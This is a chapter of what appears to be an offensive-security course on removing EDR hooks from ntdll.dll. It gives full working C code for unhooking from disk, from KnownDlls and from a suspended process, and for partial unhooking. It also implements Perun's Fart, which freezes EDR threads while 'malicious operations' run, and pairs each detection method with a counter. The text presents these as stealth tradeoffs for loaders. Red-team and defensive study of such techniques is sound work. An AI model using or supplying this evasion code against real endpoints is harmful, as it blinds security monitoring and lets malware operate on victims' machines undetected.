# 15 - Unhooking Techniques

EDR hooks live inside your process's copy of ntdll.dll. Because ntdll is mapped into your own address space, you have full read/write access to it. Unhooking means replacing the EDR-modified bytes with the original, clean bytes - restoring every hooked function to its unpatched state so API calls go straight to the kernel without passing through the EDR handler.

## Why Unhooking Works

When the EDR injects its DLL into your process, it overwrites the first bytes of key ntdll functions with `JMP` instructions pointing to the EDR's analysis code. The original bytes (the `mov r10, rcx; mov eax, SSN` syscall stub) still exist in two places:

1. **On disk** - `C:\Windows\System32\ntdll.dll` is the unmodified file
2. **In the KnownDlls section** - `\KnownDlls\ntdll.dll` is a cached, clean kernel section object
3. **In other processes** - a freshly created suspended process hasn't been hooked yet (there's a timing window)

The strategy: read clean bytes from one of these sources, overwrite the hooked in-memory copy, and hooks disappear.

## Full Unhooking from Disk

Read the clean ntdll.dll file from `C:\Windows\System32\`, find its `.text` section, and overwrite the hooked `.text` section in memory.

```c
#include <windows.h>
#include <stdio.h>

BOOL UnhookNtdllFromDisk() {
    // 1. Open the clean ntdll from disk
    HANDLE hFile = CreateFileA(
        "C:\\Windows\\System32\\ntdll.dll",
        GENERIC_READ,
        FILE_SHARE_READ,
        NULL,
        OPEN_EXISTING,
        0,
        NULL
    );
    if (hFile == INVALID_HANDLE_VALUE) return FALSE;

    // 2. Create a file mapping (section object)
    HANDLE hMapping = CreateFileMapping(hFile, NULL, PAGE_READONLY, 0, 0, NULL);
    if (!hMapping) { CloseHandle(hFile); return FALSE; }

    // 3. Map the clean ntdll into our process (read-only)
    BYTE *cleanNtdll = (BYTE*)MapViewOfFile(hMapping, FILE_MAP_READ, 0, 0, 0);
    if (!cleanNtdll) { CloseHandle(hMapping); CloseHandle(hFile); return FALSE; }

    // 4. Get the hooked ntdll base address (currently loaded in our process)
    BYTE *hookedNtdll = (BYTE*)GetModuleHandleA("ntdll.dll");

    // 5. Parse the PE headers of the clean copy to find .text section
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)cleanNtdll;
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)(cleanNtdll + dosHeader->e_lfanew);
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(ntHeaders);

    for (WORD i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
        if (memcmp(section[i].Name, ".text", 5) == 0) {
            // 6. Found .text - get its location in both copies
            //    In the CLEAN copy (file mapping): use PointerToRawData (file offset)
            //    In the HOOKED copy (loaded in memory): use VirtualAddress (RVA)
            BYTE *cleanText = cleanNtdll + section[i].PointerToRawData;
            BYTE *hookedText = hookedNtdll + section[i].VirtualAddress;
            DWORD textSize = section[i].Misc.VirtualSize;

            // 7. Make the hooked .text writable
            DWORD oldProtect;
            VirtualProtect(hookedText, textSize, PAGE_EXECUTE_READWRITE, &oldProtect);

            // 8. Overwrite hooked bytes with clean bytes
            memcpy(hookedText, cleanText, textSize);

            // 9. Restore original protection
            VirtualProtect(hookedText, textSize, oldProtect, &oldProtect);

            break;
        }
    }

    // Cleanup
    UnmapViewOfFile(cleanNtdll);
    CloseHandle(hMapping);
    CloseHandle(hFile);

    return TRUE;
}
```

### What happens step by step

| Step | What happens | Why |
|------|-------------|-----|
| Open file | `CreateFileA("ntdll.dll")` | Gets a handle to the clean file on disk |
| Map file | `CreateFileMapping` + `MapViewOfFile` | Maps file contents into memory without going through the loader |
| Find .text | Parse PE section table | `.text` contains all the code - including the hooked syscall stubs |
| Make writable | `VirtualProtect(PAGE_EXECUTE_READWRITE)` | The .text section is normally read+execute only; we need write access |
| Copy | `memcpy(hooked, clean, size)` | Every hooked JMP instruction is overwritten with the original syscall stub |
| Restore | `VirtualProtect(original)` | Put permissions back to avoid leaving RWX pages (detection signal) |

### File offset vs RVA

A critical detail: the clean copy is a raw file mapping, so section data is at `PointerToRawData` (file offset). The loaded/hooked copy has sections at `VirtualAddress` (RVA from the image base). These values differ because file alignment (typically 0x200) differs from memory alignment (typically 0x1000). Using the wrong offset gives you garbage.

### Limitations

- **File I/O is monitored**: `CreateFile` on ntdll.dll triggers the minifilter. Some EDRs flag this as suspicious.
- **VirtualProtect on .text is monitored**: Changing ntdll's code section to writable triggers EDR detection.
- **Integrity checks**: Some EDRs periodically verify that their hooks are intact. After unhooking, the next integrity check detects the tampering.

## Unhooking from KnownDlls

`\KnownDlls\ntdll.dll` is a section object cached by the kernel. Using it avoids file I/O entirely - no `CreateFile`, no minifilter event.

```c
BOOL UnhookNtdllFromKnownDlls() {
    // 1. Open the KnownDlls section for ntdll
    HANDLE hSection = NULL;
    UNICODE_STRING name;
    OBJECT_ATTRIBUTES oa;

    // We need to use ntdll functions to open KnownDlls
    // But ntdll is hooked... however, these specific functions
    // (RtlInitUnicodeString, NtOpenSection, NtMapViewOfSection)
    // are usually NOT hooked because they're not security-relevant
    typedef VOID (NTAPI *pRtlInitUnicodeString)(PUNICODE_STRING, PCWSTR);
    typedef NTSTATUS (NTAPI *pNtOpenSection)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES);
    typedef NTSTATUS (NTAPI *pNtMapViewOfSection)(HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T, PLARGE_INTEGER, PSIZE_T, DWORD, ULONG, ULONG);

    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    pRtlInitUnicodeString fRtlInit = (pRtlInitUnicodeString)GetProcAddress(ntdll, "RtlInitUnicodeString");
    pNtOpenSection fNtOpenSection = (pNtOpenSection)GetProcAddress(ntdll, "NtOpenSection");
    pNtMapViewOfSection fNtMapView = (pNtMapViewOfSection)GetProcAddress(ntdll, "NtMapViewOfSection");

    fRtlInit(&name, L"\\KnownDlls\\ntdll.dll");
    InitializeObjectAttributes(&oa, &name, OBJ_CASE_INSENSITIVE, NULL, NULL);

    // 2. Open the section
    NTSTATUS status = fNtOpenSection(&hSection, SECTION_MAP_READ, &oa);
    if (status != 0) return FALSE;

    // 3. Map it into our process
    BYTE *cleanNtdll = NULL;
    SIZE_T viewSize = 0;
    status = fNtMapView(hSection, GetCurrentProcess(), (PVOID*)&cleanNtdll,
                        0, 0, NULL, &viewSize, 1 /*ViewUnmap*/, 0, PAGE_READONLY);
    if (status != 0) { CloseHandle(hSection); return FALSE; }

    // 4. Now cleanNtdll is a properly loaded image (not a raw file)
    //    So we use VirtualAddress (not PointerToRawData)
    BYTE *hookedNtdll = (BYTE*)ntdll;

    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)cleanNtdll;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(cleanNtdll + dos->e_lfanew);
    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);

    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".text", 5) == 0) {
            // Both are mapped images, so both use VirtualAddress
            BYTE *cleanText  = cleanNtdll  + sec[i].VirtualAddress;
            BYTE *hookedText = hookedNtdll + sec[i].VirtualAddress;
            DWORD textSize   = sec[i].Misc.VirtualSize;

            DWORD old;
            VirtualProtect(hookedText, textSize, PAGE_EXECUTE_READWRITE, &old);
            memcpy(hookedText, cleanText, textSize);
            VirtualProtect(hookedText, textSize, old, &old);
            break;
        }
    }

    // Unmap clean copy
    typedef NTSTATUS (NTAPI *pNtUnmapViewOfSection)(HANDLE, PVOID);
    pNtUnmapViewOfSection fUnmap = (pNtUnmapViewOfSection)GetProcAddress(ntdll, "NtUnmapViewOfSection");
    fUnmap(GetCurrentProcess(), cleanNtdll);
    CloseHandle(hSection);

    return TRUE;
}
```

### Key difference from disk unhooking

The KnownDlls section is a **mapped image** (not a raw file), so section data is at `VirtualAddress` in both the clean and hooked copies. No PointerToRawData conversion needed.

### Advantages over disk unhooking

| | Disk | KnownDlls |
|--|------|-----------|
| File I/O | Yes (`CreateFile`) - minifilter sees it | No file I/O - uses kernel section object |
| Detection via minifilter | Easy | Not visible to minifilter |
| Need to convert file offset → RVA | Yes | No (both are mapped images) |

## Unhooking from a Suspended Process

Create a new process in a suspended state and read its ntdll before the EDR hooks it.

```c
BOOL UnhookFromSuspendedProcess() {
    // 1. Create a suspended process (any process works)
    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    CreateProcessA(
        "C:\\Windows\\System32\\notepad.exe",
        NULL, NULL, NULL, FALSE,
        CREATE_SUSPENDED,    // <-- key: process is created but not running
        NULL, NULL, &si, &pi
    );

    // 2. The new process has ntdll mapped, but the EDR hasn't hooked it yet
    //    (there's a timing window before the EDR's kernel APC runs)
    //    ntdll loads at the SAME base address in every process on a given boot
    BYTE *hookedNtdll = (BYTE*)GetModuleHandleA("ntdll.dll");
    // This base is the same in the suspended process

    // 3. Read ntdll's .text section from the suspended process
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hookedNtdll;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(hookedNtdll + dos->e_lfanew);
    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);

    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".text", 5) == 0) {
            BYTE *hookedText = hookedNtdll + sec[i].VirtualAddress;
            DWORD textSize = sec[i].Misc.VirtualSize;

            // Allocate buffer for clean bytes
            BYTE *cleanText = (BYTE*)malloc(textSize);

            // Read the clean .text from the suspended process
            SIZE_T bytesRead;
            ReadProcessMemory(
                pi.hProcess,
                hookedNtdll + sec[i].VirtualAddress,  // same RVA, same base
                cleanText,
                textSize,
                &bytesRead
            );

            // 4. Overwrite our hooked copy
            DWORD old;
            VirtualProtect(hookedText, textSize, PAGE_EXECUTE_READWRITE, &old);
            memcpy(hookedText, cleanText, textSize);
            VirtualProtect(hookedText, textSize, old, &old);

            free(cleanText);
            break;
        }
    }

    // 5. Terminate the suspended process (we don't need it)
    TerminateProcess(pi.hProcess, 0);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    return TRUE;
}
```

### Timing considerations

Modern EDRs hook very early - sometimes before `CREATE_SUSPENDED` returns. If the EDR's kernel driver uses `PsSetCreateProcessNotifyRoutineEx` to inject its DLL via a kernel APC before the first user-mode instruction runs, the suspended process may already be hooked.

Testing is required: some EDRs hook at `DLL_PROCESS_ATTACH` of their injected DLL (which runs during process init, potentially after `CREATE_SUSPENDED` returns), while others use kernel-mode APCs that complete before the call returns.

### Detection

- `CreateProcess` triggers the process creation kernel callback - the EDR sees it
- `ReadProcessMemory` on ntdll in another process is suspicious telemetry
- Creating and immediately terminating a process is an anomalous pattern

## Partial Unhooking

Instead of restoring the entire .text section, only restore the specific functions you need:

```c
void UnhookSingleFunction(const char *funcName, BYTE *cleanNtdll) {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    BYTE *hookedFunc = (BYTE*)GetProcAddress(ntdll, funcName);

    // Syscall stubs in ntdll are small - typically 20-30 bytes
    // We only need to restore the first ~20 bytes (the hook overwrites 5-14 bytes)
    
    // Find the same function in the clean copy by offset
    DWORD_PTR offset = hookedFunc - (BYTE*)ntdll;
    BYTE *cleanFunc = cleanNtdll + offset;

    DWORD old;
    VirtualProtect(hookedFunc, 20, PAGE_EXECUTE_READWRITE, &old);
    memcpy(hookedFunc, cleanFunc, 20);
    VirtualProtect(hookedFunc, 20, old, &old);
}

// Usage: only unhook what you need
UnhookSingleFunction("NtAllocateVirtualMemory", cleanNtdll);
UnhookSingleFunction("NtProtectVirtualMemory", cleanNtdll);
UnhookSingleFunction("NtWriteVirtualMemory", cleanNtdll);
UnhookSingleFunction("NtCreateThreadEx", cleanNtdll);
```

### Why partial unhooking is stealthier

- Smaller memory change - less likely to be caught by periodic integrity checks
- EDR's hooks on non-security functions remain intact - the EDR doesn't notice most of its hooks were removed
- Faster - only a few `memcpy` calls instead of a large section copy

### Drawback

You must know exactly which functions you'll call. If you miss one, it goes through the EDR handler. In practice, most loaders use a small set of well-known functions.

## Perun's Fart

A technique that suspends all EDR threads before unhooking, preventing the EDR from detecting the unhook in real-time.

### The problem with regular unhooking

```
Normal unhooking timeline:
  T=0  Your code calls VirtualProtect on ntdll .text
  T=1  EDR's hook on VirtualProtect fires - EDR logs "ntdll being made writable"
  T=2  Your code copies clean bytes
  T=3  EDR's integrity check thread wakes up - sees hooks are gone
  T=4  EDR alerts: "hooks removed from ntdll"
```

### Perun's Fart approach

```
Perun's Fart timeline:
  T=0  Enumerate all threads in the process
  T=1  Identify EDR's threads (they belong to the EDR DLL)
  T=2  Suspend all EDR threads
  T=3  Unhook ntdll (nobody watching - EDR threads are frozen)
  T=4  Perform malicious operations (injection, etc.)
  T=5  Re-hook ntdll (put the hooks back)
  T=6  Resume EDR threads
  T=7  EDR wakes up - hooks are intact - nothing suspicious detected
```

```c
#include <windows.h>
#include <tlhelp32.h>

void PerunsFart() {
    // 1. Find the EDR DLL's address range
    HMODULE hEdrDll = GetModuleHandleA("edrhook.dll");  // EDR's DLL name varies
    MODULEINFO modInfo;
    GetModuleInformation(GetCurrentProcess(), hEdrDll, &modInfo, sizeof(modInfo));
    BYTE *edrBase = (BYTE*)modInfo.lpBaseOfDll;
    BYTE *edrEnd  = edrBase + modInfo.SizeOfImage;

    // 2. Enumerate all threads in our process
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    THREADENTRY32 te = { sizeof(te) };
    DWORD myPid = GetCurrentProcessId();
    DWORD myTid = GetCurrentThreadId();

    HANDLE suspendedThreads[256];
    int count = 0;

    Thread32First(hSnap, &te);
    do {
        if (te.th32OwnerProcessID == myPid && te.th32ThreadID != myTid) {
            HANDLE hThread = OpenThread(
                THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_QUERY_INFORMATION,
                FALSE, te.th32ThreadID
            );
            if (hThread) {
                // 3. Check if thread's instruction pointer is inside the EDR DLL
                CONTEXT ctx;
                ctx.ContextFlags = CONTEXT_CONTROL;
                SuspendThread(hThread);
                GetThreadContext(hThread, &ctx);

                // If RIP is within EDR's address range, keep it suspended
                if ((BYTE*)ctx.Rip >= edrBase && (BYTE*)ctx.Rip < edrEnd) {
                    suspendedThreads[count++] = hThread;
                } else {
                    ResumeThread(hThread);
                    CloseHandle(hThread);
                }
            }
        }
    } while (Thread32Next(hSnap, &te));
    CloseHandle(hSnap);

    // 4. EDR threads are frozen - unhook ntdll
    UnhookNtdllFromDisk();  // or KnownDlls, etc.

    // 5. Perform your operations (injection, shellcode, etc.)
    // ... malicious operations here ...

    // 6. Re-hook ntdll (put EDR's hooks back) - optional
    //    Read the currently loaded (hooked) ntdll from another process
    //    or save the hooked bytes before unhooking

    // 7. Resume EDR threads
    for (int i = 0; i < count; i++) {
        ResumeThread(suspendedThreads[i]);
        CloseHandle(suspendedThreads[i]);
    }
}
```

### Practical considerations

- **Identifying EDR threads**: check if the thread's start address or current RIP falls within the EDR's DLL. Some EDR threads run from system DLLs (thread pool), making identification harder.
- **Re-hooking**: to fully hide the unhook, you need to restore the hooks after your operations. Save the hooked bytes before overwriting them, and put them back before resuming EDR threads.
- **Timing**: the window between suspend and resume must be short. An EDR that uses heartbeats to its cloud backend might flag a gap in communication.

## How EDRs Detect Unhooking

### Periodic integrity checks

Some EDRs periodically compare the in-memory ntdll .text section against a known-good copy:

```c
// EDR's integrity check thread (simplified)
void IntegrityCheckLoop() {
    BYTE *originalBytes = SaveOriginalNtdllBytes(); // saved at hook time
    
    while (TRUE) {
        Sleep(5000);  // check every 5 seconds
        
        BYTE *currentNtdll = GetModuleHandle("ntdll.dll");
        // Compare saved hooks against current state
        for (each hooked function) {
            if (memcmp(currentHook, savedHook, hookSize) != 0) {
                AlertTampering("ntdll hooks removed!");
            }
        }
    }
}
```

**Counter**: Perun's Fart (suspend the integrity check thread), or time your unhooking between checks.

### VirtualProtect monitoring

The EDR hooks `NtProtectVirtualMemory`. When you call `VirtualProtect` on ntdll's .text section, the hook handler fires *before* the protection change happens:

```
Your code: VirtualProtect(ntdll_text, PAGE_READWRITE)
  → EDR hook fires: "ntdll code section being made writable? ALERT"
```

**Counter**: Use a direct syscall for `NtProtectVirtualMemory` - the hook doesn't fire. But then you need the SSN without calling hooked functions... chicken-and-egg.

**Solution**: Use Hell's Gate / Halo's Gate to resolve the SSN from the hooked ntdll (the SSN bytes are usually still visible even in hooked functions), then make the direct syscall.

### Kernel-mode ETW events

The Threat Intelligence ETW provider can detect `NtProtectVirtualMemory` calls that target ntdll's code section, regardless of user-mode hooks.

**Counter**: no user-mode bypass for kernel ETW. This is where unhooking alone falls short and you need combined techniques (indirect syscalls + unhooking + timing).

### Page guard detection

Some EDRs set the `PAGE_GUARD` flag on ntdll's .text section. Any access triggers a `STATUS_GUARD_PAGE_VIOLATION` exception that the EDR catches in its exception handler.

**Counter**: remove the `PAGE_GUARD` flag first with `VirtualProtect` - but that itself may be monitored.

## Choosing an Unhooking Source

| Source | No File I/O | Avoids Minifilter | Timing-Independent | Complexity |
|--------|------------|-------------------|-------------------|------------|
| From disk | No | No | Yes | Low |
| From KnownDlls | Yes | Yes | Yes | Medium |
| From suspended process | No file I/O for ntdll | Partially | Race condition | High |
| From debug process | No file I/O for ntdll | Partially | Race condition | High |

**Recommendation**: KnownDlls is the best balance of stealth and reliability. No file I/O, no minifilter events, no timing issues, and the mapped image format simplifies the code.

---

## Key Takeaways

1. Unhooking replaces EDR-modified ntdll bytes with clean originals - hooks disappear
2. Three sources for clean bytes: disk file, KnownDlls section, or a fresh process's copy
3. KnownDlls avoids file I/O and minifilter detection - generally the best source
4. Partial unhooking (only the functions you need) is stealthier than full .text replacement
5. Perun's Fart suspends EDR threads to prevent real-time detection of the unhook
6. EDRs detect unhooking via periodic integrity checks, VirtualProtect monitoring, and kernel ETW
7. Unhooking is most effective when combined with other techniques (direct syscalls for the unhook itself, timing attacks against integrity checks)

---

[← Previous: 14 - Direct & Indirect Syscalls](14-syscalls.md) | [Next: 16 - Call Stack Spoofing →](16-call-stack-spoofing.md)
